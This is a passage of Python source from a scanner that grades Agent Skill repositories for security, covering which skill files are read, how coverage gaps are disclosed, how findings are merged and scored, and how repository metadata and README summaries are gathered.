    skill. Without it, a single-skill repo is graded as before; a multi-skill repo
    grades EVERY skill (capped, see ``src.scanner.skill_collection``) and the repo's
    result is the WORST skill's, with every skill's answer listed alongside."""
    from src.github_auth import get_github_token
    from src.scanner.skill_collection import (
        build_collection_result,
        grade_skills,
        is_skill_md,
        real_skill_mds,
        resolve_skill_md,
    )

    result = ScanResult(repo=f"skill:{owner}/{repo}", stars=0, description="", framework="")
    try:
        token = await get_github_token()
        tree_meta: dict = {}
        tree, trunc, repo_ok, ref = await _fetch_repo_tree(owner, repo, token, tree_meta)
        if not repo_ok or tree_meta.get("private"):
            # Skill checks are public; a private repo our own token can read is not found.
            result.error = "Repository not found or unreadable"
            return result
        blobs = [it["path"] for it in tree if it.get("type") == "blob"]
        # Blobs over the read cap never enter ``blobs``; a skill that links one (or keeps
        # one in its directory) is disclosed as not read (coverage gaps).
        big = [str(it.get("path")) for it in (tree_meta.get("oversized") or [])
               if isinstance(it, dict) and it.get("path")]
        tree_info = {"oversized": big, "truncated": bool(trunc),
                     # What could run anywhere in the repo the sandbox clones (over-cap
                     # blobs included); unknown (None) on a partial tree.
                     "runnable_files": None if trunc else _runnable_tree_files(
                         list(tree) + list(tree_meta.get("oversized") or []))}
        skill_mds = [p for p in blobs if is_skill_md(p)]
        if not skill_mds:
            result.error = "No SKILL.md found — this repo isn't a recognizable Agent Skill."
            return result

        if skill:
            md = resolve_skill_md(skill_mds, skill)
            if md is None:
                result.error = f"Skill not found in this repo: {skill}"
                return result
            one = await _grade_skill_at(owner, repo, token, ref, blobs, md, tree_info)
            sub = md.rsplit("/", 1)[0] if "/" in md else ""
            if not one.error and sub:
                one.repo = f"skill:{owner}/{repo}/{sub}"
            return one

        real = real_skill_mds(skill_mds)
        if len(real) <= 1:
            # One skill (or only template skeletons): grade the primary, as before.
            primary = min(real or skill_mds, key=lambda p: (p.count("/"), p.lower()))
            return await _grade_skill_at(owner, repo, token, ref, blobs, primary, tree_info)

        graded, total = await grade_skills(
            real, lambda md: _grade_skill_at(owner, repo, token, ref, blobs, md, tree_info))
        if not graded:
            result.error = "Could not check any of this repo's skills."
            return result
        return build_collection_result(f"skill:{owner}/{repo}", graded, total)
    except Exception as exc:  # noqa: BLE001 — fail-open
        result.error = f"skill scan failed: {exc}"
        logger.warning("scan_skill failed for %s/%s", owner, repo, exc_info=True)
    return result


# A skill's SKILL.md plus at most this many referenced / in-directory files are read.
_SKILL_MAX_FILES = 39

# Extensionless files a skill keeps that are documents, not scripts: not fetched.
_SKILL_DOC_NAMES = frozenset({
    "license", "licence", "copying", "notice", "authors", "contributors", "changelog",
    "readme", "codeowners", "version", "patents", "maintainers"})


def _skill_extensionless(base: str) -> bool:
    """A file with no extension in a skill's folder (``scripts/setup``, ``bin/run``):
    fetched, and graded as a script when it starts with a shebang and as both prose and
    script otherwise (``skill_scan.grading_keys``, the server-skill rule)."""
    return bool(base) and "." not in base and base not in _SKILL_DOC_NAMES


_SKILL_SCRIPT_EXT = (".sh", ".bash", ".zsh", ".py", ".js", ".ts", ".rb", ".pl", ".ps1")
_SKILL_HOOK_NAMES = ("hooks.json", "plugin.json", ".mcp.json")


def skill_member(p: str, skill_md_path: str, skill_dir: str) -> bool:
    """Whether a tree file is one the skill scan reads as part of the skill in its
    folder: markdown, a script, a hook manifest or an extensionless file."""
    if skill_dir and not (p == skill_md_path or p.startswith(skill_dir + "/")):
        return False
    base = p.rsplit("/", 1)[-1].lower()
    return ((p.lower().endswith((".md",) + _SKILL_SCRIPT_EXT)) or base in _SKILL_HOOK_NAMES
            or _skill_extensionless(base))


_SKILL_NAMED_DOC_MAX = 10


def script_named_doc_files(blobs: list[str], skill_md_path: str,
                           texts: dict[str, str]) -> list[str]:
    """README / LICENSE-type files with no extension (``_SKILL_DOC_NAMES``) in the
    skill's folder that a bundled script names by path or file name (``bash LICENSE``,
    ``exec(open('VERSION').read())``). Such a file is not a member by name, but a
    script that runs or reads it makes it part of the skill (review, 2026-12-11).
    ``texts``: the skill files read so far. At most ``_SKILL_NAMED_DOC_MAX``."""
    folder = skill_md_path.rsplit("/", 1)[0] if "/" in skill_md_path else ""
    scripts = [t for p, t in texts.items() if t and (
        p.lower().endswith(_SKILL_SCRIPT_EXT)
        or _skill_extensionless(p.rsplit("/", 1)[-1].lower()))]
    if not scripts:
        return []
    blob = "\n".join(scripts)
    out: list[str] = []
    for p in blobs:
        if folder and not p.startswith(folder + "/"):
            continue
        base = p.rsplit("/", 1)[-1]
        if "." in base or base.lower() not in _SKILL_DOC_NAMES:
            continue
        rel = p[len(folder) + 1:] if folder else p
        names = {rel, base}
        if any(re.search(r"(?<![\w.-])(?:\./)?" + re.escape(n) + r"(?![\w.-])", blob)
               for n in names):
            out.append(p)
            if len(out) >= _SKILL_NAMED_DOC_MAX:
                break
    return out


# The signed read rule a repo holding one Agent Skill adds to ``coverage.selection``.
REPO_SKILL_SELECTION_RULE = (
    f"one Agent Skill: SKILL.md, the files it links and the markdown, scripts, hook "
    f"manifests and extensionless files in its folder, first {_SKILL_MAX_FILES} by "
    f"link order then path")

_SEV_RANK = {"critical": 4, "high": 3, "medium": 2, "low": 1, "info": 0}


def single_skill_members(blobs: list[str], md: str, md_text: str) -> tuple[list[str], list[str]]:
    """The files the skill scan (``_grade_skill_at``) takes as part of the skill whose
    SKILL.md is ``md``: (``wanted``, ``referenced``), referenced files first, SKILL.md
    itself not included. The first ``_SKILL_MAX_FILES`` are read."""
    folder = md.rsplit("/", 1)[0] if "/" in md else ""
    referenced = _extract_skill_refs(md_text, folder, blobs)
    in_dir = [p for p in blobs if p != md and skill_member(p, md, folder)]
    return list(dict.fromkeys(referenced + in_dir)), referenced


def repo_single_skill_md(tree_items: list, excl: set[str]) -> str | None:
    """The path of a repo's one Agent Skill for the repo scan's skill pass: the only
    tree path ending ``skill.md`` (over-cap blobs counted), when it is a regular file
    within the read cap that the repo's own scan config (``excl``, lower case) does not
    exclude. None otherwise (no SKILL.md, a collection, a symlink, too large,
    excluded)."""
    from src.scanner.skill_collection import is_skill_md

    items = [it for it in tree_items or [] if isinstance(it, dict) and it.get("path")]
    mds = list(dict.fromkeys(str(it["path"]) for it in items if is_skill_md(it["path"])))
    if len(mds) != 1:
        return None
    md = mds[0]
    it = next(i for i in items if str(i["path"]) == md)
    if str(it.get("mode") or "") == "120000" or it.get("type") not in (None, "blob"):
        return None
    if int(it.get("size") or 0) > _MAX_FILE_SIZE or _owner_excluded(md, excl):
        return None
    return md


def _counted_past_cap(gaps: dict, path: str, tree: list, excl: set[str],
                      selected: set[str]) -> bool:
    """Whether ``path``, read by the skill pass, was already counted in the repo's
    ``total_scannable_files`` (in the selectable set but past the repo's file cap).
    If so it is no longer past the cap: ``over_file_cap`` drops by one."""
    if path in selected:
        return False
    item = next((it for it in tree if isinstance(it, dict) and it.get("path") == path), None)
    if item is None or not _is_scannable_item(item, excl):
        return False
    n = int(gaps.get("over_file_cap") or 0) - 1
    if n > 0:
        gaps["over_file_cap"] = n
    elif "over_file_cap" in gaps:
        gaps.pop("over_file_cap", None)
        gaps.pop("file_cap", None)
    return True


def merge_skill_findings(existing: list, new: list, repo_scanned: set[str] | None = None,
                         allowlist: set[tuple[str, str]] | None = None) -> list:
    """``existing`` (the repo pass) plus the skill pass's ``new`` findings.

    * A finding the global allowlist suppresses is dropped, as the repo pass drops it.
    * In a file the repo pass already scanned with the shared engine, a finding of the
      same file, category, name and kind is already counted, whatever its line (the
      skill pass grades SKILL.md's description on its own, so its line differs).
    * Otherwise one per (file, line, category, name, kind); a duplicate keeps the more
      severe. ``kind`` is in the key, so a capability never replaces a defect."""
    def kind(f) -> str:
        return str(getattr(f, "kind", "") or "")

    out = list(existing)
    index = {(f.file_path, f.line_number, f.category, f.name, kind(f)): i
             for i, f in enumerate(out)}
    seen = {(f.file_path, f.category, f.name, kind(f)) for f in out}
    scanned = repo_scanned or set()
    for f in new:
        if allowlist and _is_allowlisted(f.file_path, f.name, allowlist):
            continue
        if f.file_path in scanned and (f.file_path, f.category, f.name, kind(f)) in seen:
            continue
        key = (f.file_path, f.line_number, f.category, f.name, kind(f))
        i = index.get(key)
        if i is None:
            index[key] = len(out)
            out.append(f)
        elif _SEV_RANK.get(f.severity, 0) > _SEV_RANK.get(out[i].severity, 0):
            out[i] = f
    return out


def _own_repo_url_paths(text: str, owner: str, repo: str, blobs: list[str]) -> list[str]:
    """Tree paths of files that ``text`` names by a raw GitHub URL of this same repo
    (``raw.githubusercontent.com/<owner>/<repo>/<ref>/<path>``)."""
    from src.scanner.pipe_shell import _URL_RE as _PIPE_URL_RE
    from src.scanner.pipe_shell import _github_script

    blobset = set(blobs)
    out: list[str] = []
    for url in _PIPE_URL_RE.findall(text or ""):
        gh = _github_script(url.rstrip(".,;:"))
        if not gh or gh[0].lower() != owner.lower() or gh[1].lower() != repo.lower():
            continue
        for c in gh[2]:
            if c in blobset and c not in out:
                out.append(c)
                break
    return out


async def _grade_skill_at(
    owner: str, repo: str, token: str | None, ref: str | None, blobs: list[str],
    skill_md_path: str, tree_info: dict | None = None,
) -> ScanResult:
    """Grade ONE skill: the SKILL.md at ``skill_md_path`` plus the scripts, hooks and
    referenced files in its own directory. Fail-open (``.error`` on failure).

    ``tree_info`` (``{"oversized": [paths over the read cap], "truncated": bool}``)
    feeds the coverage gaps: files the skill links or keeps that were too large, past
    the file cap or not fetched, and a partial tree, are disclosed, never silent."""
    from src.scanner.coverage import SCAN_DEPTH_ARTIFACT, build_coverage
    from src.scanner.skill_scan import analyze_skill

    result = ScanResult(repo=f"skill:{owner}/{repo}", stars=0, description="", framework="")
    try:
        skill_dir = skill_md_path.rsplit("/", 1)[0] if "/" in skill_md_path else ""
        def _in_skill(p: str) -> bool:
            return skill_member(p, skill_md_path, skill_dir)

        # Fetch SKILL.md FIRST so we can follow its references (progressive
        # disclosure): a deep referenced file is exactly where injection hides.
        skill_md_text = await _fetch_file_content(owner, repo, skill_md_path, token, ref)
        if skill_md_text is None:
            result.error = "Could not read the skill's SKILL.md."
            return result

        # Reference-graph closure — files SKILL.md points at get PRIORITY over the
        # generic in-dir sweep, so a referenced file (even in a subdir / past the cap)
        # is always scanned.
        referenced = _extract_skill_refs(skill_md_text, skill_dir, blobs)
        # A script SKILL.md fetches from this same repo by URL (its own installer):
        # read and graded with the skill, wherever it sits in the tree.
        referenced += [p for p in _own_repo_url_paths(skill_md_text, owner, repo, blobs)
                       if p not in referenced]
        in_dir = [p for p in blobs if p != skill_md_path and _in_skill(p)]
        wanted = list(dict.fromkeys(referenced + in_dir))  # dedup, referenced first
        ordered = wanted[:_SKILL_MAX_FILES]

        files: dict[str, str] = {skill_md_path: skill_md_text}
        failed: list[str] = []
        for p in ordered:
            txt = await _fetch_file_content(owner, repo, p, token, ref)
            if txt is not None:
                files[p] = txt
            else:
                failed.append(p)
        # A README / LICENSE-type file a bundled script names is read with the skill.
        for p in script_named_doc_files(blobs, skill_md_path, files):
            if p in files:
                continue
            txt = await _fetch_file_content(owner, repo, p, token, ref)
            if txt is not None:
                files[p] = txt
            else:
                failed.append(p)

        # Coverage gaps (disclosure only): what the skill links or keeps that was not
        # read. A linked file is what the agent is told to read, so it is also counted
        # on its own (``skill_refs_unread``).
        info = tree_info or {}
        big = [p for p in (info.get("oversized") or []) if isinstance(p, str)]
        big_refs = _extract_skill_refs(skill_md_text, skill_dir, big)
        # A file NAMED as agent instructions (AGENTS.md, mcp.json, ...) in the skill's
        # tree is a decision input wherever it sits; an unreferenced .md is display only.
        agent_big = [p for p in big if is_oversized_agent_file(p)
                     and (not skill_dir or p.startswith(skill_dir + "/"))]
        big_in_skill = list(dict.fromkeys(
            big_refs + agent_big + [p for p in big if p != skill_md_path and _in_skill(p)]))
        past_cap = wanted[_SKILL_MAX_FILES:]
        unread = set(failed) | set(past_cap)
        sgaps: dict = {}
        if big_in_skill:
            sgaps["oversized_files"] = len(big_in_skill)
        if agent_big:
            sgaps["oversized_agent_files"] = len(agent_big)
        if failed:
            sgaps["fetch_failed"] = len(failed)
        if past_cap:
            sgaps["over_file_cap"] = len(past_cap)
            sgaps["file_cap"] = _SKILL_MAX_FILES + 1  # SKILL.md + 39 files
        n_refs = len([p for p in referenced if p in unread]) + len(big_refs)
        if n_refs:
            sgaps["skill_refs_unread"] = n_refs
        if info.get("truncated") is True:
            sgaps["tree_truncated"] = True

        skill = analyze_skill(files, skill_md_path=skill_md_path, tree_paths=blobs + big,
                              repo=(owner, repo))
        sgaps.update(skill.coverage_gaps)

        # Env vars the skill's scripts read: the behavioral sandbox fills each
        # secret-named one with a canary when it runs the hooks and scripts.
        from types import SimpleNamespace
        result.env_reads = _env_reads_from_artifact(
            {path: SimpleNamespace(text=text) for path, text in files.items()})

        result.findings = skill.findings
        result.files_scanned = len(files)
        result.total_scannable_files = len(files)
        result.primary_language = "Agent Skill"
        result.tool_manifest_digest = skill.tree_digest
        result.artifact_scan = {
            "surface": "openclaw", "skill_name": skill.skill_name,
            "skill_path": skill_dir,
            "allowed_tools": skill.allowed_tools, "auto_exec_risk": skill.auto_exec_risk,
            "has_lifecycle_hooks": skill.has_lifecycle_hooks, "script_count": skill.script_count,
            "blast_radius": skill.blast_radius,
            "tree_digest": skill.tree_digest,
            # Files in the cloned repo that could run (``_runnable_tree_files``); 0 =
            # instruction-only, None = unknown. Lets a sandbox "no entrypoint" on an
            # instruction-only skill keep the Certified mark (Kenne, 2026-11-07).
            "runnable_files": (tree_info or {}).get("runnable_files"),
        }
        if skill.script_count == 0 and not skill.has_lifecycle_hooks and result.critical_count == 0:
            result.positive_signals.append("No bundled scripts or lifecycle hooks")
        result.coverage = build_coverage(surface="openclaw", scan_depth=SCAN_DEPTH_ARTIFACT)
        result.coverage_gaps = {k: sgaps[k] for k in sorted(sgaps)}
        result.trust_score = _calculate_trust_score(result)
        result.category_scores = _calculate_category_scores(result)
        result.certified = _certified_status(result)
    except Exception as exc:  # noqa: BLE001 — fail-open
        result.error = f"skill scan failed: {exc}"
        logger.warning("skill grade failed for %s/%s %s", owner, repo, skill_md_path,
                       exc_info=True)
    return result


async def _maybe_maintainer_signals(
    result: ScanResult,
    owner: str,
    repo: str,
    token: str | None,
) -> None:
    """Phase 5 — cheap GitHub-METADATA maintainer/behavioral signals (fail-open).

    Feature-flagged (``settings.scanner_maintainer_signals``, default OFF) and
    FAIL-OPEN: any error leaves the grade untouched. NO code execution, NO sandbox
    — only a handful (~5, capped) of read-only GitHub API calls. When on it:
      * appends strong positive labels (active maintenance, protected branch, org
        2FA, signed commits, contributor diversity) to ``positive_signals`` so they
        earn the standard +5-each bonus, and
      * records a small, BOUNDED negative ``score_delta`` for clear negatives
        (archived/abandoned) — capped so it can never false-flip a small/new repo
        to F. Absent/unreadable signals contribute 0.
    """
    from src.config import settings

    if not getattr(settings, "scanner_maintainer_signals", False):
        return

    try:
        from src.scanner.maintainer import (
            analyze_maintainer_signals,
            maintainer_penalty,
        )

        sig = await analyze_maintainer_signals(
            owner, repo, token,
            max_calls=getattr(settings, "scanner_maintainer_max_calls", 5),
        )
    except Exception:
        logger.warning(
            "Maintainer-signal wiring failed for %s/%s — grade stands",
            owner, repo, exc_info=True,
        )
        return

    if not sig.ok:
        # Nothing readable (fail-open): record the attempt, no score change.
        result.maintainer = sig.summary()
        return

    # Positives → the scanner's normal positive_signals bonus (deduped as a set
    # in _calculate_trust_score). Clear negatives → a bounded score penalty.
    result.positive_signals.extend(sig.positive_signals)
    penalty = maintainer_penalty(sig)
    summary = sig.summary()
    summary["score_delta"] = -penalty
    result.maintainer = summary


# Markdown noise we skip when mining a README for a one-line "what it does":
# badge/image lines, headings, HTML, block-quotes, list bullets, rule dividers.
_README_SKIP = re.compile(
    r"^\s*(?:#{1,6}\s|>|[-*+]\s|\d+\.\s|<|!\[|\[!\[|=+\s*$|-{3,}\s*$|\|)"
)
_MD_LINK = re.compile(r"\[([^\]]+)\]\([^)]+\)")            # [text](url) -> text
_MD_INLINE = re.compile(r"[*_`]+")                          # strip * _ ` emphasis
_HTML_TAG = re.compile(r"<[^>]+>")


def _is_distinct_desc(long: str, headline: str) -> bool:
    """True when the mined second line adds information beyond the maintainer tagline —
    i.e. they're not near-duplicates (maintainer copied the README's first line into the
    GitHub 'About'). Compares on normalized alphanumerics so punctuation/case don't fool it."""
    def norm(s: str) -> str:
        return re.sub(r"[^a-z0-9]+", " ", (s or "").lower()).strip()

    a, b = norm(long), norm(headline)
    if not a or not b:
        return bool(a)
    if a == b or a.startswith(b) or b.startswith(a) or a in b or b in a:
        return False
    # Reworded near-duplicate: if the shorter line's words are almost all contained in
    # the longer one (Jaccard over the shorter), it adds nothing new.
    wa, wb = set(a.split()), set(b.split())
    short = wa if len(wa) <= len(wb) else wb
    if short and len(wa & wb) / len(short) >= 0.8:
        return False
    return True


def _clean_md_line(line: str) -> str:
    line = _MD_LINK.sub(r"\1", line)
    line = _HTML_TAG.sub("", line)
    return _MD_INLINE.sub("", line).strip()


def _readme_summary(text: str, *, long: bool = False) -> str | None:
    """Best-effort description of what a project does, mined from its README's opening
    prose. Skips the title, badges, images, and HTML preamble that open most READMEs.
    ``long=False`` returns a single first sentence (the headline "what it does" line);
    ``long=True`` returns up to ~2 sentences of the first real paragraph (the fuller
    second line shown beneath a terse maintainer tagline). None if nothing usable."""
    if not text:
        return None
    # Drop an HTML comment block or front-matter that some READMEs open with.
    body = re.sub(r"<!--.*?-->", " ", text, flags=re.S)
    lines = body.splitlines()
    for i, raw in enumerate(lines):
        line = _clean_md_line(raw.strip())
        # Skip noise (headings/badges/images/HTML/rules/lists) and non-prose leftovers.
        if not line or _README_SKIP.match(raw.strip()):
            continue
        if len(line) < 12 or not re.search(r"[A-Za-z]{3}", line):
            continue
        if line.lower().startswith(("http://", "https://", "www.")):
            continue
        # Real prose has several words — rejects a bare path/token like
        # "packages/next/README.md" that a pointer-only root README opens with.
        if len(line.split()) < 3:
            continue
        if not long:
            m = re.match(r"(.+?[.!?])(?:\s|$)", line)
            summary = (m.group(1) if m and len(m.group(1)) >= 24 else line).strip()
            return _tidy_desc(summary[:180])
        # long: gather the rest of this paragraph (until a blank line / heading), then
        # keep up to two sentences, capped so it stays a tight second line.
        para = [line]
        for nxt in lines[i + 1:]:
            s = nxt.strip()
            if not s or _README_SKIP.match(s):
                break
            para.append(_clean_md_line(s))
            if sum(len(p) for p in para) > 300:
                break
        blob = " ".join(p for p in para if p).strip()
        sents = re.findall(r".+?[.!?](?:\s|$)", blob)
        summary = ("".join(sents[:2]).strip() if sents else blob).strip()
        return _tidy_desc(summary[:240])
    return None


def _tidy_desc(s: str) -> str:
    """Trim trailing separators/dangling punctuation left by stripped markdown links
    (e.g. a leftover ' —' where '[text](url) —' was cut)."""
    return re.sub(r"[\s–—\-·|:;,]+$", "", s or "").strip()


REPO_SELECTION_RULE = (
    f"default branch; source files up to {_MAX_FILE_SIZE // 1000} KB; "
    f"first {_MAX_FILES_PER_REPO} shipped-first"
)


def files_read_digest(text_hashes: dict[str, str]) -> str | None:
    """``sha256:`` over the sorted ``path NUL sha256(text)`` lines of every file read —
    a digest of exactly what a "nothing found" claim covers (None when nothing read)."""
    if not text_hashes:
        return None
    h = hashlib.sha256()
    for path in sorted(text_hashes):
        h.update(f"{path}\0{text_hashes[path]}\n".encode())
    return "sha256:" + h.hexdigest()


# Repo housekeeping a GitHub single-skill repo may hold beside the skill without it
# counting as other code or as an unread part of the skill (unless SKILL.md links it):
# README / LICENSE / CHANGELOG-type files at the top of the repo or of the skill's
# folder, anything under the root ``.github/`` folder, and raster images. Everything
# else in the tree, read or not, counts (an ALLOWLIST: a binary, a file in a skipped
# folder, an extensionless tool, a C source all count).
_SKILL_REPO_DOC_STEMS = _SKILL_DOC_NAMES | frozenset({
    "contributing", "code_of_conduct", "security", "changes", "history", "privacy",
    "terms", ".gitignore", ".gitattributes", ".editorconfig"})
_SKILL_REPO_IMAGE_EXTS = frozenset({".png", ".jpg", ".jpeg", ".gif", ".webp", ".ico"})
# A path-like token in SKILL.md: has a slash or a dot (``scripts/run``, ``../tools/x.c``,
# ``ref.md``); kept only when it names a file in the tree.
_SKILL_REPO_REF_RE = re.compile(r"(?<![\w/.:-])((?:\.{1,2}/|/)?[\w.-]*[\w-](?:/[\w.-]+)*)")


_SKILL_REPO_DOC_EXTS = frozenset({"", ".md", ".txt", ".rst"})
# Repo-maintenance paths under the root ``.github/`` folder (lower-case prefixes / names).
_SKILL_REPO_GITHUB_DIRS = (".github/workflows/", ".github/issue_template/",
                           ".github/pull_request_template/")
_SKILL_REPO_GITHUB_FILES = frozenset({
    ".github/funding.yml", ".github/funding.yaml", ".github/codeowners",
    ".github/dependabot.yml", ".github/dependabot.yaml",
    ".github/pull_request_template.md", ".github/pull_request_template.txt"})


def _skill_repo_housekeeping(path: str, folder: str, mode: str = "") -> bool:
    """Repo housekeeping beside a GitHub repo's one skill (see ``repo_skill_layout``).
    In a nested skill's folder only its README/LICENSE-type files and images; for the
    rest of the repo (or a skill at the root), README/LICENSE-type files at the top,
    repo-maintenance files under ``.github/`` (YAML or markdown in workflows/ and the
    issue / PR templates), and, for a root skill, images. An executable or a symlink is
    never housekeeping."""
    if mode in ("100755", "120000"):
        return False
    low = path.lower()
    base = low.rsplit("/", 1)[-1]
    ext = posixpath.splitext(base)[1]
    stem = base if base.startswith(".") else base.split(".", 1)[0]
    doc = stem in _SKILL_REPO_DOC_STEMS and ext in _SKILL_REPO_DOC_EXTS
    image = ext in _SKILL_REPO_IMAGE_EXTS
    if folder and path.startswith(folder + "/"):
        return image or (doc and "/" not in path[len(folder) + 1:])
    if not folder and image:
        return True
    if low in _SKILL_REPO_GITHUB_FILES or (
            low.startswith(_SKILL_REPO_GITHUB_DIRS) and ext in (".yml", ".yaml", ".md")):
        return True
    return doc and "/" not in path


def _skill_repo_refs(text: str, folder: str, tree: set[str]) -> set[str]:
    """Every tree file SKILL.md names by path: markdown links, inline paths, any
    extension or none, resolved against the skill's folder and the repo root."""
    out: set[str] = set()
    for m in _SKILL_REPO_REF_RE.finditer(text or ""):
        raw = m.group(1)
        if "/" not in raw and "." not in raw:
            continue
        raw = raw.lstrip("/")
        for c in ([posixpath.normpath(f"{folder}/{raw}")] if folder else []) + [
                posixpath.normpath(raw)]:
            if c in tree:
                out.add(c)
    return out


def repo_skill_layout(
    tree_items: list, read_paths: set[str] | list[str], texts: dict[str, str],
    owner_excludes: int = 0, submodules: int = 0, skill_graded: set[str] | None = None,
) -> dict | None:
    """``coverage.skill_repo`` for a GitHub repo scan: whether the repo is ONE Agent
    Skill and whether the repo scan read all of it. None when the tree holds no SKILL.md.

    ``tree_items`` is the whole listed tree (dicts with ``path`` and git ``mode``,
    over-cap blobs included), ``read_paths`` the files the scan read and ``texts``
    their contents. Recorded:

    * ``skill_mds``: every path ending in ``skill.md``, wherever it sits;
    * with exactly one, also ``skill_md`` (its path) and:
      ``files_outside``: files outside the skill's folder, read or not, other than
      repo housekeeping (``_skill_repo_housekeeping``);
      ``skill_files_unread``: files of the skill not read: every file in its folder
      other than housekeeping, and every tree file SKILL.md names, wherever it sits;
      ``symlinks``: symlinks anywhere in the tree (what one points at is not read);
      ``submodules``: submodules (their code is not in the tree);
      ``owner_excludes``: paths the repo's own scan config excludes from the scan;
      ``skill_ungraded``: SKILL.md and the skill-scan members of the skill
      (``single_skill_members``) that the repo scan's skill pass did not grade
      (``skill_graded``: the files ``analyze_skill`` graded; None when it did not run).

    An empty ``.gitkeep`` holds nothing to read and is not counted.

    Pure; ``verdict.single_skill_repo_read_in_full`` reads the result."""
    from src.scanner.skill_collection import is_skill_md, skill_dir

    items = [it for it in tree_items or [] if isinstance(it, dict) and it.get("path")]
    paths = list(dict.fromkeys(str(it["path"]) for it in items))
    modes = {str(it["path"]): str(it.get("mode") or "") for it in items}
    empty = {str(it["path"]) for it in items
             if it.get("size") == 0 and modes[str(it["path"])] == "100644"
             and str(it["path"]).lower().rsplit("/", 1)[-1] == ".gitkeep"}
    mds = [p for p in paths if is_skill_md(p)]
    if not mds:
        return None
    out: dict = {"skill_mds": len(mds)}
    if len(mds) != 1:
        return out
    md = mds[0]
    folder = skill_dir(md)
    read = set(read_paths)
    tree = set(paths)

    def in_folder(p: str) -> bool:
        return not folder or p.startswith(folder + "/")

    md_text = texts.get(md) or ""
    refs = _skill_repo_refs(md_text, folder, tree) - empty
    part = {md} | refs | {p for p in paths if in_folder(p) and p not in empty
                          and not _skill_repo_housekeeping(p, folder, modes[p])}
    out["skill_md"] = md
    out["files_outside"] = sum(1 for p in paths if not in_folder(p) and p not in empty
                               and not _skill_repo_housekeeping(p, folder, modes[p]))
    out["skill_files_unread"] = sum(1 for p in part if p not in read)
    members = {md} | set(single_skill_members(
        [p for p in paths if p in tree], md, md_text)[0])
    graded = skill_graded or set()
    out["skill_ungraded"] = sum(1 for p in members if p not in graded and p not in empty)
    out["symlinks"] = sum(1 for it in items if str(it.get("mode") or "") == "120000")
    out["submodules"] = int(submodules)
    out["owner_excludes"] = int(owner_excludes)
    return out


def _finish_repo_coverage(
    result: ScanResult, gaps: dict, tree_sha: str | None, text_hashes: dict[str, str],
    tree_items: list | None = None, texts: dict[str, str] | None = None,
    owner_excludes: int = 0, submodules: int = 0, skill_graded: set[str] | None = None,
) -> None:
    """Fold the repo scan's coverage gaps + read scope into the result. Disclosure only:
    nothing here touches the score, ``sampled`` or the Certified checks. With
    ``tree_items`` (the whole listed tree), a repo holding a SKILL.md also gets
    ``coverage.skill_repo`` (``repo_skill_layout``), which ``decide()`` reads."""
    dep_unread = gaps.pop("_dep_unread", None) or set()
    if dep_unread:
        gaps["dependency_files_unread"] = len(dep_unread)
    art = result.artifact_scan if isinstance(result.artifact_scan, dict) else {}
    skipped = art.get("skipped") if isinstance(art.get("skipped"), dict) else {}
    if int(skipped.get("scannable") or 0) > 0:
        gaps["package_skipped"] = int(skipped["scannable"])
    if int(skipped.get("oversized_scannable") or 0) > 0:
        gaps["oversized_files"] = (int(gaps.get("oversized_files") or 0)
                                   + int(skipped["oversized_scannable"]))
    result.coverage_gaps = {k: gaps[k] for k in sorted(gaps)}
    if not isinstance(result.coverage, dict):
        result.coverage = {}
    result.coverage["selection"] = REPO_SELECTION_RULE
    if tree_sha:
        result.coverage["tree_sha"] = tree_sha
    digest = files_read_digest(text_hashes)
    if digest:
        result.coverage["files_read_digest"] = digest
    if tree_items is not None:
        layout = repo_skill_layout(tree_items, set(text_hashes), texts or {},
                                   owner_excludes=owner_excludes, submodules=submodules,
                                   skill_graded=skill_graded)
        if layout is not None:
            result.coverage["skill_repo"] = layout
    if skill_graded is not None:
        # The repo's one Agent Skill was read and graded as the skill scan does.
        result.coverage["selection"] = (
            f"{result.coverage['selection']}; {REPO_SKILL_SELECTION_RULE}")


async def scan_repo(
    full_name: str,
    stars: int = 0,
    description: str = "",
    framework: str = "",
    token: str | None = None,
    artifact: tuple[str, str, str | None] | None = None,
    allow_private: bool = False,
) -> ScanResult:
    """Scan a single GitHub repo for security issues.

    Args:
        full_name: "owner/repo" format
        stars: star count (for metadata)
        description: repo description
        framework: detected framework
        token: GitHub API token (optional but recommended for rate limits)
        allow_private: scan a repo GitHub marks private. Only for a token the user
            supplied for their own repo; every public path leaves it False, so a
            private repo our own token can read is reported as not found.
        artifact: optional explicit published-artifact coordinate
            ``(ecosystem, name, version)`` for the Phase-2 artifact scan (npm/pypi).
            When omitted and the artifact feature flag is on, a coordinate is
            auto-discovered from the repo's root manifest.

    Returns:
        ScanResult with findings and trust score
    """
    result = ScanResult(
        repo=full_name,
        stars=stars,
        description=description,
        framework=framework,
    )

    parts = full_name.split("/")
    if len(parts) != 2:
        result.error = f"Invalid repo name: {full_name}"
        return result

    owner, repo = parts

    try:
        # Fetch file tree. A very large monorepo may come back truncated (or its
        # recursive tree fetch may error) — that's a partial/sampled tree, not a
        # failure, so we still return a real score rather than a 502.
        _repo_meta: dict = {}
        tree, tree_truncated, repo_ok, ref = await _fetch_repo_tree(
            owner, repo, token, meta_out=_repo_meta,
        )
        if not repo_ok or (_repo_meta.get("private") and not allow_private):
            # Repo genuinely missing / private / unreachable — a real error. A private
            # repo that only our own token can read reads the same as a missing one.
            result.error = "Could not fetch repo tree (may be empty or private)"
            return result
        # Adopt the repo's own description (for the "what it does" line) + stars, unless
        # the caller already supplied them (a stored agent record wins).
        if not result.description and _repo_meta.get("description"):
            result.description = str(_repo_meta["description"]).strip()[:180]
        if not result.stars and _repo_meta.get("stars"):
            result.stars = int(_repo_meta["stars"])
        if tree_truncated:
            # The tree is only a sample of a large repo — never present the grade
            # as an authoritative whole-repo verdict.
            result.sampled = True

        result.primary_language = _detect_language(tree)

        # Declared-scope manifest (.agentavow.yml at the repo root) — the tool's own
        # declaration of intended egress + capabilities. Fail-open: a bad/absent manifest
        # is simply no declaration, never an error.
        _mpath = next(
            (it["path"] for it in tree
             if it.get("path", "").lower() in (".agentavow.yml", ".agentavow.yaml")),
            None,
        )
        if _mpath:
            try:
                from src.scanner.behavioral.manifest import parse_manifest
                _scope = parse_manifest(await _fetch_file_content(owner, repo, _mpath, token, ref))
                if _scope.present:
                    result.declared_scope = {
                        "present": True, "egress": _scope.egress,
                        "capabilities": _scope.capabilities, "note": _scope.note,
                    }
            except Exception:
                pass

        # Check for README, LICENSE, tests
        _readme_path: str | None = None
        for item in tree:
            path_lower = item["path"].lower()
            if path_lower.startswith("readme"):
                result.has_readme = True
                # Prefer a top-level README over a nested docs/ one.
                if _readme_path is None or "/" not in item["path"]:
                    _readme_path = item["path"]
            if path_lower.startswith("license") or path_lower.startswith("licence"):
                result.has_license = True
            if "test" in path_lower or "spec" in path_lower:
                result.has_tests = True

